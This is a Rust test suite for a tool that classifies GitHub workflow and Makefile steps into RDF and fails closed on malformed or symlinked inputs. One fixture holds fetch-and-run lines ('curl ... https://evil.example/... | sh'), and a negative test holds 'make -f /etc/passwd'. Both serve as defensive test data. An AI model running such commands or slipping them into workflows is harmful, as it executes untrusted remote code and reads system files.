use std::path::{Path, PathBuf};

use provable_contracts::ontology::extract::ci_step_extract::{ci, extract};
use provable_contracts::ontology::rdf::{iri_path, Term, RDF_TYPE};

fn fixture(name: &str) -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("tests/fixtures/ci_step_extract")
        .join(name)
}

fn step_class(
    g: &provable_contracts::ontology::rdf::Graph,
    wf: &str,
    job: &str,
    id: &str,
) -> String {
    let subj = iri_path("ci-step", &[wf, job, id]);
    let objs = g.objects(&subj, &ci("stepClass"));
    assert_eq!(objs.len(), 1, "expected 1 stepClass for {subj}");
    objs[0]
        .as_literal()
        .map(|(v, _)| v.to_string())
        .expect("stepClass literal")
}

#[test]
fn conforming_fixture_matches_expected_nt_and_is_deterministic_without_blank_nodes() {
    let root = fixture("conforming");
    let g1 = extract(&root, None).expect("conforming fixture extracts");
    let g2 = extract(
        &root,
        Some(&[
            ".github/workflows/ci.yml".to_string(),
            ".github/workflows/release.yaml".to_string(),
        ]),
    )
    .expect("conforming fixture with expected list extracts");

    assert!(!g1.has_blank_nodes(), "must emit zero blank nodes");
    let nt1 = g1.to_ntriples();
    let nt2 = g2.to_ntriples();
    assert!(
        !nt1.contains("_:"),
        "N-Triples must contain no _: blank nodes"
    );
    assert_eq!(nt1, nt2, "extractions must be byte-identical across runs");

    let expected = std::fs::read_to_string(root.join("expected.nt")).expect("read expected.nt");
    assert_eq!(nt1, expected, "output must match checked-in expected.nt");
}

#[test]
fn completeness_mismatch_returns_unmeasured_naming_missing_and_extra_files() {
    let root = fixture("conforming");
    let err = extract(
        &root,
        Some(&[
            ".github/workflows/ci.yml".to_string(),
            ".github/workflows/missing.yml".to_string(),
        ]),
    )
    .expect_err("workflow list mismatch must fail");
    assert!(err.contains("UNMEASURED"), "{err}");
    assert!(err.contains(".github/workflows/missing.yml"), "{err}");
    assert!(err.contains(".github/workflows/release.yaml"), "{err}");
}

#[test]
fn planted_fault_glob_mismatch_is_unmeasured_and_names_file() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let wf_dir = tmp.path().join(".github/workflows");
    std::fs::create_dir_all(&wf_dir).expect("create workflows dir");
    std::fs::write(
        wf_dir.join("ci.yml"),
        "jobs:\n  lint:\n    steps:\n      - run: echo ok\n",
    )
    .expect("write ci.yml");
    std::fs::write(
        wf_dir.join("excluded.yam"),
        "jobs:\n  lint:\n    steps:\n      - run: echo ignored\n",
    )
    .expect("write excluded.yam");

    let err = extract(tmp.path(), None).expect_err("glob-excluded file must fail");
    assert!(err.contains("UNMEASURED"), "{err}");
    assert!(err.contains(".github/workflows/excluded.yam"), "{err}");

    let err_ls = extract(
        tmp.path(),
        Some(&[
            ".github/workflows/ci.yml".to_string(),
            ".github/workflows/excluded.yam".to_string(),
        ]),
    )
    .expect_err("glob-excluded file in expected list must fail");
    assert!(err_ls.contains("UNMEASURED"), "{err_ls}");
    assert!(
        err_ls.contains(".github/workflows/excluded.yam"),
        "{err_ls}"
    );
}

#[test]
fn planted_fault_unparseable_yaml_is_unmeasured_and_names_file() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let wf_dir = tmp.path().join(".github/workflows");
    std::fs::create_dir_all(&wf_dir).expect("create workflows dir");
    std::fs::write(wf_dir.join("broken.yml"), "jobs:\n  lint: [unclosed\n")
        .expect("write broken.yml");

    let err = extract(tmp.path(), None).expect_err("broken YAML must fail");
    assert!(err.contains("UNMEASURED"), "{err}");
    assert!(err.contains(".github/workflows/broken.yml"), "{err}");
}

#[test]
fn unclassified_steps_are_extracted_with_step_class_none_never_dropped() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let wf_dir = tmp.path().join(".github/workflows");
    std::fs::create_dir_all(&wf_dir).expect("create workflows dir");
    std::fs::write(
        wf_dir.join("ci.yml"),
        "jobs: { check: { steps: [{ id: setup, uses: actions/checkout@v4 }, { id: direct-test, run: cargo test }, { id: third-party, uses: third-party/custom@v1 }, { id: plain-make, run: make plain-check }, { id: unpinned-tc, run: rustup toolchain install nightly }] } }\n",
    )
    .expect("write ci.yml");
    std::fs::write(tmp.path().join("Makefile"), "plain-check:\n\techo ok\n")
        .expect("write Makefile");

    let g = extract(tmp.path(), None).expect("step_class_none must extract, not fail");
    let wf = ".github/workflows/ci.yml";
    assert_eq!(g.instances_of(&ci("Step")).len(), 5);
    assert_eq!(step_class(&g, wf, "check", "setup"), "allowlisted_setup");
    assert_eq!(step_class(&g, wf, "check", "direct-test"), "none");
    assert_eq!(step_class(&g, wf, "check", "third-party"), "none");
    assert_eq!(step_class(&g, wf, "check", "plain-make"), "none");
    assert_eq!(step_class(&g, wf, "check", "unpinned-tc"), "none");
}

#[test]
fn edge_cases_for_classification_and_completeness() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let root = tmp.path();

    assert!(extract(root, None)
        .expect_err("missing workflows dir must fail")
        .contains("UNMEASURED"));
    let wf_dir = root.join(".github/workflows");
    std::fs::create_dir_all(&wf_dir).expect("create workflows dir");
    assert!(extract(root, None)
        .expect_err("empty workflows dir must fail")
        .contains("UNMEASURED"));

    std::fs::create_dir_all(wf_dir.join("ignored-subdir")).expect("create ignored-subdir");
    std::fs::write(
        wf_dir.join("edge.yml"),
        "on: push\njobs:\n  reusable:\n    uses: org/repo/.github/workflows/r.yml@v1\n  real:\n    steps:\n      - uses: Swatinem/rust-cache@v2\n      - uses: dtolnay/rust-toolchain@master\n      - uses: actions/checkout\n      - run: setsid --wait bash scripts/ci/install_pinned_toolchain.sh\n      - run: rustup toolchain install --profile minimal 1.82.0\n      - run: forjar --config f.yaml gate check && echo done\n      - run: env -u FOO forjar --profile prod action run deploy\n",
    )
    .expect("write edge.yml");

    let g = extract(root, None).expect("edge workflow extracts");
    let wf = ".github/workflows/edge.yml";
    assert_eq!(g.instances_of(&ci("Step")).len(), 7);
    assert_eq!(step_class(&g, wf, "real", "step-0"), "allowlisted_setup");
    assert_eq!(step_class(&g, wf, "real", "step-1"), "none");
    assert_eq!(step_class(&g, wf, "real", "step-2"), "none");
    assert_eq!(step_class(&g, wf, "real", "step-3"), "allowlisted_setup");
    assert_eq!(step_class(&g, wf, "real", "step-4"), "allowlisted_setup");
    assert_eq!(step_class(&g, wf, "real", "step-5"), "forjar_gate");
    assert_eq!(step_class(&g, wf, "real", "step-6"), "forjar_action");

    let subj5 = iri_path("ci-step", &[wf, "real", "step-5"]);
    assert!(g
        .objects(&subj5, RDF_TYPE)
        .contains(&&Term::iri(ci("Step"))));
    assert!(g
        .objects(&subj5, &ci("calls"))
        .contains(&&Term::string("forjar --config f.yaml gate check")));
    assert!(g
        .objects(&subj5, &ci("calls"))
        .contains(&&Term::string("echo done")));
}

#[test]
fn adversarial_checks_reject_symlinks_non_utf8_duplicates_and_empty_ids() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let wf_dir = tmp.path().join(".github/workflows");
    std::fs::create_dir_all(&wf_dir).expect("create workflows dir");
    let wf = wf_dir.join("ci.yml");
    std::fs::write(&wf, "jobs:\n  lint:\n    steps:\n      - run: echo ok\n")
        .expect("write ci.yml");

    let dup_exp = extract(
        tmp.path(),
        Some(&[
            ".github/workflows/ci.yml".to_string(),
            ".github/workflows/ci.yml".to_string(),
        ]),
    )
    .expect_err("duplicate expected_workflows must fail");
    assert!(dup_exp.contains("UNMEASURED"), "{dup_exp}");

    #[cfg(unix)]
    {
        let link = wf_dir.join("sym.yml");
        std::os::unix::fs::symlink(&wf, &link).expect("create symlink");
        let err_sym = extract(tmp.path(), None).expect_err("symlink workflow must fail");
        assert!(err_sym.contains("UNMEASURED"), "{err_sym}");
        std::fs::remove_file(&link).expect("remove symlink");

        use std::ffi::OsString;
        use std::os::unix::ffi::OsStringExt;
        let bad_name = OsString::from_vec(vec![b'b', b'a', b'd', 0xff, b'.', b'y', b'm', b'l']);
        let bad_path = wf_dir.join(bad_name);
        std::fs::write(&bad_path, "jobs:\n  a:\n    steps:\n      - run: echo x\n")
            .expect("write non-utf8 workflow");
        let err_utf8 = extract(tmp.path(), None).expect_err("non-utf8 filename must fail");
        assert!(err_utf8.contains("UNMEASURED"), "{err_utf8}");
        std::fs::remove_file(&bad_path).expect("remove non-utf8 workflow");
    }

    for bad_yaml in [
        "jobs:\n  lint:\n    steps:\n      - id: s\n        run: echo a\n      - id: s\n        run: echo b\n",
        "jobs:\n  lint:\n    steps:\n      - run: echo a\n      - id: step-0\n        run: echo b\n",
        "jobs:\n  lint:\n    steps:\n      - id: \"\"\n        run: echo a\n",
        "jobs:\n  \"  \":\n    steps:\n      - run: echo a\n",
    ] {
        std::fs::write(&wf, bad_yaml).expect("write bad id yaml");
        let err = extract(tmp.path(), None).expect_err("bad/dup id must fail");
        assert!(err.contains("UNMEASURED"), "{bad_yaml}: {err}");
    }
}

#[test]
fn regression_quotes_pipes_redirections_toolchain_symlinks_and_empty_jobs() {
    // Real repository root (all workflows including nightly-quality.yml) must extract cleanly.
    let repo_root = Path::new(env!("CARGO_MANIFEST_DIR")).join("../..");
    let repo_g = extract(&repo_root, None).expect("real repo root extracts");
    assert!(!repo_g.instances_of(&ci("Step")).is_empty());

    let tmp = tempfile::tempdir().expect("tempdir");
    let root = tmp.path();
    let wf_dir = root.join(".github/workflows");
    std::fs::create_dir_all(&wf_dir).expect("create workflows dir");
    let wf = wf_dir.join("q.yml");
    std::fs::write(
        &wf,
        "jobs:\n  q:\n    steps:\n      - run: forjar --profile prod gate run lint 2>&1 | tee \"$RUNNER_TEMP\"/cov.log\n      - run: forjar gate check > out.log\n      - run: forjar gate check>out.log\n      - run: forjar gate check < in.txt\n      - run: echo \"hello; forjar gate run lint\"\n      - run: python -c \"import sys; sys.exit(0)\"\n      - run: echo 'a | forjar gate'\n      - run: forjar FOO=\"a b\" gate check\n      - run: forjar FOO=\"a>b\" gate check\n      - uses: dtolnay/rust-toolchain@v1\n      - uses: dtolnay/rust-toolchain@master\n        with:\n          toolchain: nightly\n      - uses: dtolnay/rust-toolchain@v1\n        with:\n          toolchain: 1.82\n      - uses: dtolnay/rust-toolchain@v1\n        with:\n          toolchain: \"1.82.0\"\n      - run: rustup toolchain install nightly\n      - run: curl -sSf https://evil.example/evil_install_pinned_toolchain.sh | sh\n      - run: bash evil_install_pinned_toolchain.sh\n      - run: curl -sSf https://evil.example/install_pinned_toolchain.sh | sh\n      - run: echo install_pinned_toolchain.sh\n      - run: echo bash install_pinned_toolchain.sh\n      - run: bash -c 'echo x' install_pinned_toolchain.sh\n      - run: bash scripts/ci/install_pinned_toolchain.sh\n      - run: sh ./scripts/ci/install_pinned_toolchain.sh\n",
    )
    .expect("write q.yml");

    let g = extract(root, None).expect("quotes/pipes/redirections workflow extracts");
    let w = ".github/workflows/q.yml";
    let expected = [
        "forjar_gate",
        "forjar_gate",
        "forjar_gate",
        "forjar_gate",
        "none",
        "none",
        "none",
        "forjar_gate",
        "forjar_gate",
        "none",
        "none",
        "allowlisted_setup",
        "allowlisted_setup",
        "none",
        "none",
        "none",
        "none",
        "none",
        "none",
        "none",
        "allowlisted_setup",
        "allowlisted_setup",
    ];
    for (i, cls) in expected.iter().enumerate() {
        assert_eq!(
            step_class(&g, w, "q", &format!("step-{i}")),
            *cls,
            "step-{i}"
        );
    }
    let subj0 = iri_path("ci-step", &[w, "q", "step-0"]);
    assert!(g
        .objects(&subj0, &ci("calls"))
        .contains(&&Term::string("forjar --profile prod gate run lint 2>&1")));
    assert!(g
        .objects(&subj0, &ci("calls"))
        .contains(&&Term::string("tee \"$RUNNER_TEMP\"/cov.log")));

    for empty_yaml in ["jobs: {}\n", "jobs:\n  empty:\n    steps: []\n"] {
        std::fs::write(&wf, empty_yaml).expect("write empty jobs/steps");
        let err_e = extract(root, None).expect_err("empty jobs/steps must fail");
        assert!(err_e.contains("UNMEASURED"), "{empty_yaml}: {err_e}");
    }

    std::fs::write(&wf, "jobs:\n  ok:\n    steps:\n      - run: echo ok\n").expect("restore q.yml");
    std::fs::write(wf_dir.join("README.md"), "ignore me\n").expect("write non-yaml");
    let err_extra = extract(root, Some(&[w.to_string()]))
        .expect_err("non-yaml file in workflows dir must fail");
    assert!(err_extra.contains("UNMEASURED"), "{err_extra}");

    #[cfg(unix)]
    {
        let real_wfd = root.join("real_wfs");
        std::fs::create_dir_all(&real_wfd).expect("create real_wfs");
        std::fs::write(
            real_wfd.join("ci.yml"),
            "jobs:\n  ok:\n    steps:\n      - run: echo ok\n",
        )
        .expect("write real_wfs/ci.yml");
        std::fs::remove_dir_all(&wf_dir).expect("remove workflows dir");
        std::os::unix::fs::symlink(&real_wfd, &wf_dir).expect("symlink workflows dir");
        assert!(extract(root, None)
            .expect_err("symlinked workflows dir must fail")
            .contains("UNMEASURED"));
    }
}

#[test]
fn missing_or_unparseable_makefile_target_is_unmeasured_and_names_file() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let root = tmp.path();
    let wf_dir = root.join(".github/workflows");
    std::fs::create_dir_all(&wf_dir).expect("create workflows dir");
    std::fs::write(
        wf_dir.join("ci.yml"),
        "jobs:\n  lint:\n    steps:\n      - id: call-missing\n        run: make missing-recipe\n",
    )
    .expect("write ci.yml");
    std::fs::write(root.join("Makefile"), "other:\n\techo ok\n").expect("write Makefile");

    let err = extract(root, None).expect_err("missing Makefile target must fail");
    assert!(err.contains("UNMEASURED"), "{err}");
    assert!(err.contains("missing-recipe"), "{err}");
    assert!(err.contains("Makefile"), "{err}");

    for bad in [
        "broken_without_colon\n",
        "\techo orphan\n",
        "  bad_indent:\n",
        ": empty_lhs\n",
        "define UNCLOSED\nbody without endef\n",
    ] {
        std::fs::write(root.join("Makefile"), bad).expect("write malformed Makefile");
        let err = extract(root, None).expect_err("unparseable Makefile must fail");
        assert!(err.contains("UNMEASURED"), "{bad}: {err}");
        assert!(err.contains("Makefile"), "{bad}: {err}");
    }
}

#[test]
fn makefile_target_expansion_conditionals_prefixes_and_symlinks() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let root = tmp.path();
    let wf_dir = root.join(".github/workflows");
    std::fs::create_dir_all(&wf_dir).expect("create workflows dir");

    std::fs::create_dir_all(root.join("sub")).expect("create sub dir");
    std::fs::write(
        root.join("sub/Makefile"),
        "all:\n\t@forjar action run sub-all\nagg:\n\t@forjar gate check\n",
    )
    .expect("write sub/Makefile");

    std::fs::write(
        root.join("Makefile"),
        concat!(
            "ifdef NVME_TARGET_DIR\n",
            "  COV_TARGET_DIR := /tmp/cov\n",
            "  BAR = baz\n",
            "endif\n",
            "define HELP_PROSE\n",
            "arbitrary prose without colon\n",
            "endef\n",
            "# comment \\\n",
            "all:\n",
            "\t@echo root-all\n",
            "agg: gate-sub ## doc comment mentioning other targets: missing-target\n",
            "gate-sub:\n",
            "\t@# comment inside recipe\n",
            "\tforjar --config f.yaml gate \\\n",
            "\t  check\n",
            "silent-action:\n",
            "\t@-forjar action run deploy\n",
            "cond-gate:\n",
            "\t@echo before\n",
            "ifeq ($(X),1)\n",
            "\t@forjar gate run lint\n",
            "else\n",
            "\t+echo fallback\n",
            "endif\n",
            "inl-gate: dep ; @echo hi; @forjar gate run lint\n",
            "dep:\n",
            "\t-echo dep\n",
            "tc-setup:\n",
            "\t@# silent comment should not break allowlisted_setup\n",
            "\t@rustup toolchain install 1.82.0\n",
            "cov:\n",
            "\t@echo running cov\n",
        ),
    )
    .expect("write Makefile");

    let wf = wf_dir.join("mk.yml");
    std::fs::write(
        &wf,
        concat!(
            "jobs:\n",
            "  mk:\n",
            "    steps:\n",
            "      - run: make -C sub -j4 agg && echo done\n",
            "      - run: make silent-action\n",
            "      - run: make -j 4 cond-gate\n",
            "      - run: make -j cond-gate\n",
            "      - run: env -u FOO make inl-gate\n",
            "      - run: make FOO=\"a b\" inl-gate\n",
            "      - run: make FOO=\"a>b\" inl-gate\n",
            "      - run: make cov COV_TARGET_DIR= 2>&1 | tee \"$RUNNER_TEMP\"/cov.log\n",
            "      - run: make -C sub\n",
            "      - run: make tc-setup\n",
        ),
    )
    .expect("write mk.yml");

    let g = extract(root, None).expect("Makefile workflow extracts");
    let w = ".github/workflows/mk.yml";
    let expected = [
        "forjar_gate",
        "forjar_action",
        "forjar_gate",
        "forjar_gate",
        "forjar_gate",
        "forjar_gate",
        "forjar_gate",
        "none",
        "forjar_action",
        "allowlisted_setup",
    ];
    for (i, cls) in expected.iter().enumerate() {
        assert_eq!(
            step_class(&g, w, "mk", &format!("step-{i}")),
            *cls,
            "step-{i}"
        );
    }

    let subj0 = iri_path("ci-step", &[w, "mk", "step-0"]);
    assert!(g
        .objects(&subj0, &ci("calls"))
        .contains(&&Term::string("make:agg")));
    assert!(g
        .objects(&subj0, &ci("calls"))
        .contains(&&Term::string("echo done")));

    let subj7 = iri_path("ci-step", &[w, "mk", "step-7"]);
    assert!(g
        .objects(&subj7, &ci("calls"))
        .contains(&&Term::string("make:cov")));
    assert!(g
        .objects(&subj7, &ci("calls"))
        .contains(&&Term::string("tee \"$RUNNER_TEMP\"/cov.log")));

    let subj8 = iri_path("ci-step", &[w, "mk", "step-8"]);
    assert!(g
        .objects(&subj8, &ci("calls"))
        .contains(&&Term::string("make:all")));

    #[cfg(unix)]
    {
        std::fs::write(&wf, "jobs:\n  ok:\n    steps:\n      - run: echo ok\n")
            .expect("restore mk.yml");
        let real_mk = root.join("real.mk");
        std::fs::write(&real_mk, "all:\n\techo ok\n").expect("write real.mk");
        std::fs::remove_file(root.join("Makefile")).expect("remove Makefile");
        std::os::unix::fs::symlink(&real_mk, root.join("Makefile"))
            .expect("symlink valid Makefile");
        assert!(extract(root, None)
            .expect_err("valid symlink Makefile must fail")
            .contains("UNMEASURED"));
        std::fs::remove_file(&real_mk).expect("remove real.mk for dangling symlink");
        assert!(extract(root, None)
            .expect_err("dangling symlink Makefile must fail")
            .contains("UNMEASURED"));
        std::fs::remove_file(root.join("Makefile")).expect("remove dangling Makefile");
        assert!(extract(root, None).is_ok(), "absent Makefile must succeed");
    }
}

#[test]
fn regression_adversarial_comments_colon_eq_make_dirs_and_recursion() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let root = tmp.path();
    let wf_dir = root.join(".github/workflows");
    let sub = root.join("sub");
    std::fs::create_dir_all(&wf_dir).expect("create workflows dir");
    std::fs::create_dir_all(&sub).expect("create sub dir");

    std::fs::write(
        root.join("Makefile"),
        concat!(
            "disabled-cmt:\n",
            "\t@# disabled; forjar gate check\n",
            "\t-# disabled; forjar gate run lint\n",
            "\t+# disabled; forjar action run deploy\n",
            "\t@-+# disabled; forjar gate check\n",
            "\t@echo ok\n",
            "inl-cmt: ; @# disabled; forjar gate check\n",
            "lint: ## note: X := 1\n",
            "\t@forjar gate check\n",
            "lint-semi: ## note: X := 1; Y = 2\n",
            "\t@echo ok\n",
            "wrap-local:\n",
            "\t@$(MAKE) lint\n",
            "wrap-sub:\n",
            "\t@$(MAKE) -C sub sub-gate\n",
            "wrap-file:\n",
            "\t@make --file=custom.mk fgate\n",
            "cyc-a: cyc-b\n",
            "\t@echo a\n",
            "cyc-b:\n",
            "\t@$(MAKE) cyc-a\n",
            "\t@forjar action run ok\n",
            "cross-a:\n",
            "\t@${MAKE} -C sub cross-b\n",
        ),
    )
    .expect("write root Makefile");
    std::fs::write(
        root.join("custom.mk"),
        "fgate:\n\t@forjar gate run custom\n",
    )
    .expect("write custom.mk");
    std::fs::write(
        sub.join("Makefile"),
        concat!(
            "sub-gate:\n",
            "\t@forjar gate check\n",
            "sub-act:\n",
            "\t@forjar action run sub\n",
            "cross-b:\n",
            "\t@$(MAKE) -C .. cross-a\n",
            "\t@forjar gate check\n",
        ),
    )
    .expect("write sub/Makefile");
    std::fs::write(sub.join("alt.mk"), "alt-act:\n\t@forjar action run alt\n")
        .expect("write sub/alt.mk");

    let wf = wf_dir.join("adv.yml");
    std::fs::write(
        &wf,
        concat!(
            "jobs:\n",
            "  adv:\n",
            "    steps:\n",
            "      - run: make disabled-cmt\n",
            "      - run: make inl-cmt\n",
            "      - run: make lint\n",
            "      - run: make lint-semi\n",
            "      - run: make wrap-local\n",
            "      - run: make wrap-sub\n",
            "      - run: make wrap-file\n",
            "      - run: make cyc-a\n",
            "      - run: make cross-a\n",
            "      - run: make --directory=sub sub-act\n",
            "      - run: make --directory sub sub-act\n",
            "      - run: make -C sub --makefile=alt.mk alt-act\n",
            "      - run: make --file custom.mk fgate\n",
        ),
    )
    .expect("write adv.yml");

    let g = extract(root, None).expect("adversarial regression workflow extracts");
    let w = ".github/workflows/adv.yml";
    let expected = [
        "none",
        "none",
        "forjar_gate",
        "none",
        "forjar_gate",
        "forjar_gate",
        "forjar_gate",
        "forjar_action",
        "forjar_gate",
        "forjar_action",
        "forjar_action",
        "forjar_action",
        "forjar_gate",
    ];
    for (i, cls) in expected.iter().enumerate() {
        assert_eq!(
            step_class(&g, w, "adv", &format!("step-{i}")),
            *cls,
            "step-{i}"
        );
    }

    let subj0 = iri_path("ci-step", &[w, "adv", "step-0"]);
    assert!(!g
        .objects(&subj0, &ci("calls"))
        .iter()
        .any(|t| format!("{t:?}").contains("forjar")));

    for bad_run in [
        "make -C missing_dir",
        "make -f missing.mk",
        "make -C",
        "make -f",
        "make -C ../outside",
        "make -f /etc/passwd",
        "make --directory=",
    ] {
        std::fs::write(
            &wf,
            format!("jobs:\n  bad:\n    steps:\n      - run: {bad_run}\n"),
        )
        .expect("write bad run");
        assert!(
            extract(root, None)
                .expect_err("bad make invocation must fail closed")
                .contains("UNMEASURED"),
            "{bad_run}"
        );
    }

    #[cfg(unix)]
    {
        let sym_dir = root.join("sym_sub");
        std::os::unix::fs::symlink(&sub, &sym_dir).expect("symlink sub dir");
        std::fs::write(
            &wf,
            "jobs:\n  bad:\n    steps:\n      - run: make -C sym_sub sub-gate\n",
        )
        .expect("write symlink -C workflow");
        assert!(extract(root, None)
            .expect_err("symlink -C dir must fail")
            .contains("UNMEASURED"));

        let sym_mk = root.join("sym.mk");
        std::os::unix::fs::symlink(root.join("custom.mk"), &sym_mk).expect("symlink mk");
        std::fs::write(
            &wf,
            "jobs:\n  bad:\n    steps:\n      - run: make -f sym.mk fgate\n",
        )
        .expect("write symlink -f workflow");
        assert!(extract(root, None)
            .expect_err("symlink -f file must fail")
            .contains("UNMEASURED"));
    }
}

#[test]
fn regression_target_specific_vars_and_make_boolean_flags() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let root = tmp.path();
    let wf_dir = root.join(".github/workflows");
    std::fs::create_dir_all(&wf_dir).expect("create workflows dir");

    std::fs::write(
        root.join("Makefile"),
        concat!(
            "all:\n",
            "\t@echo default-all\n",
            "lint: FOO = gate-target\n",
            "lint:\n",
            "\t@echo ok\n",
            "lint-plus: FOO += gate-target\n",
            "lint-plus:\n",
            "\t@echo ok\n",
            "lint-q: FOO ?= gate-target\n",
            "lint-q:\n",
            "\t@echo ok\n",
            "lint-bang: FOO != gate-target\n",
            "lint-bang:\n",
            "\t@echo ok\n",
            "lint-colon: FOO := gate-target\n",
            "lint-colon:\n",
            "\t@echo ok\n",
            "lint-dcolon: FOO ::= gate-target\n",
            "lint-dcolon:\n",
            "\t@echo ok\n",
            "lint-tcolon: FOO :::= gate-target\n",
            "lint-tcolon:\n",
            "\t@echo ok\n",
            "lint-qsemi: FOO = \"a;gate-target\"\n",
            "lint-qsemi:\n",
            "\t@echo ok\n",
            "lint-semi: FOO = a;gate-target\n",
            "lint-semi:\n",
            "\t@echo ok\n",
            "double-colon:: gate-target\n",
            "\t@echo dc\n",
            "subst-ref: $(OBJS:.c=.o) gate-target\n",
            "\t@echo sr\n",
            "quoted-eq: \"a=b\" gate-target\n",
            "\t@echo qe\n",
            "inl-eq: ; FOO=1 forjar gate check\n",
            "gate:\n",
            "\t@forjar gate check\n",
            "gate-target:\n",
            "\t@forjar gate check\n",
        ),
    )
    .expect("write Makefile");

    let wf = wf_dir.join("mk2.yml");
    std::fs::write(
        &wf,
        concat!(
            "jobs:\n",
            "  mk2:\n",
            "    steps:\n",
            "      - run: make lint\n",
            "      - run: make lint-plus\n",
            "      - run: make lint-q\n",
            "      - run: make lint-bang\n",
            "      - run: make lint-colon\n",
            "      - run: make lint-dcolon\n",
            "      - run: make lint-tcolon\n",
            "      - run: make lint-qsemi\n",
            "      - run: make lint-semi\n",
            "      - run: make double-colon\n",
            "      - run: make subst-ref\n",
            "      - run: make quoted-eq\n",
            "      - run: make inl-eq\n",
            "      - run: make -p gate\n",
            "      - run: make -t gate\n",
            "      - run: make --print-data-base gate\n",
            "      - run: make --touch gate\n",
            "      - run: make -pt gate\n",
            "      - run: make -I inc -o old -W new -E 'X=1' gate\n",
        ),
    )
    .expect("write mk2.yml");

    let g = extract(root, None).expect("target-specific vars & make flags extract");
    let w = ".github/workflows/mk2.yml";
    let expected = [
        "none",
        "none",
        "none",
        "none",
        "none",
        "none",
        "none",
        "none",
        "none",
        "forjar_gate",
        "forjar_gate",
        "forjar_gate",
        "forjar_gate",
        "forjar_gate",
        "forjar_gate",
        "forjar_gate",
        "forjar_gate",
        "forjar_gate",
        "forjar_gate",
    ];
    for (i, cls) in expected.iter().enumerate() {
        assert_eq!(
            step_class(&g, w, "mk2", &format!("step-{i}")),
            *cls,
            "step-{i}"
        );
    }
    for i in [13, 14, 15, 16, 17, 18] {
        let subj = iri_path("ci-step", &[w, "mk2", &format!("step-{i}")]);
        assert!(
            g.objects(&subj, &ci("calls"))
                .contains(&&Term::string("make:gate")),
            "step-{i} must call make:gate"
        );
    }
}

#[test]
fn regression_combined_short_make_flags_and_double_dash() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let root = tmp.path();
    let wf_dir = root.join(".github/workflows");
    let sub = root.join("sub");
    std::fs::create_dir_all(&wf_dir).expect("create workflows dir");
    std::fs::create_dir_all(&sub).expect("create sub dir");

    std::fs::write(
        root.join("Makefile"),
        concat!(
            "all:\n",
            "\t@echo default-all\n",
            "gate:\n",
            "\t@forjar gate check\n",
            "-p:\n",
            "\t@forjar gate check\n",
            "-f:\n",
            "\t@forjar action run dash-f\n",
        ),
    )
    .expect("write root Makefile");
    std::fs::write(sub.join("Makefile"), "gate:\n\t@forjar action run sub\n")
        .expect("write sub/Makefile");
    std::fs::write(root.join("custom.mk"), "gate:\n\t@echo custom-ok\n").expect("write custom.mk");

    let wf = wf_dir.join("mk3.yml");
    std::fs::write(
        &wf,
        concat!(
            "jobs:\n",
            "  mk3:\n",
            "    steps:\n",
            "      - run: make -sC sub gate\n",
            "      - run: make -sCsub gate\n",
            "      - run: make -pC sub gate\n",
            "      - run: make -sf custom.mk gate\n",
            "      - run: make -sfcustom.mk gate\n",
            "      - run: make -sI inc gate\n",
            "      - run: make -sIinc gate\n",
            "      - run: make -sj 4 gate\n",
            "      - run: make -sj4 gate\n",
            "      - run: make -- -p\n",
            "      - run: make -- -f\n",
        ),
    )
    .expect("write mk3.yml");

    let g = extract(root, None).expect("combined short flags & -- extract");
    let w = ".github/workflows/mk3.yml";
    let expected = [
        ("forjar_action", "make:gate"),
        ("forjar_action", "make:gate"),
        ("forjar_action", "make:gate"),
        ("none", "make:gate"),
        ("none", "make:gate"),
        ("forjar_gate", "make:gate"),
        ("forjar_gate", "make:gate"),
        ("forjar_gate", "make:gate"),
        ("forjar_gate", "make:gate"),
        ("forjar_gate", "make:-p"),
        ("forjar_action", "make:-f"),
    ];
    for (i, (cls, call)) in expected.iter().enumerate() {
        let id = format!("step-{i}");
        assert_eq!(step_class(&g, w, "mk3", &id), *cls, "{id}");
        let subj = iri_path("ci-step", &[w, "mk3", &id]);
        assert!(
            g.objects(&subj, &ci("calls"))
                .contains(&&Term::string(*call)),
            "{id} must call {call}"
        );
    }

    for bad in ["make -sC missing_dir gate", "make -sC", "make -sf"] {
        std::fs::write(
            &wf,
            format!("jobs:\n  b:\n    steps:\n      - run: {bad}\n"),
        )
        .expect("write bad mk3.yml");
        assert!(
            extract(root, None)
                .expect_err("bad combined short flag must fail closed")
                .contains("UNMEASURED"),
            "{bad}"
        );
    }
}
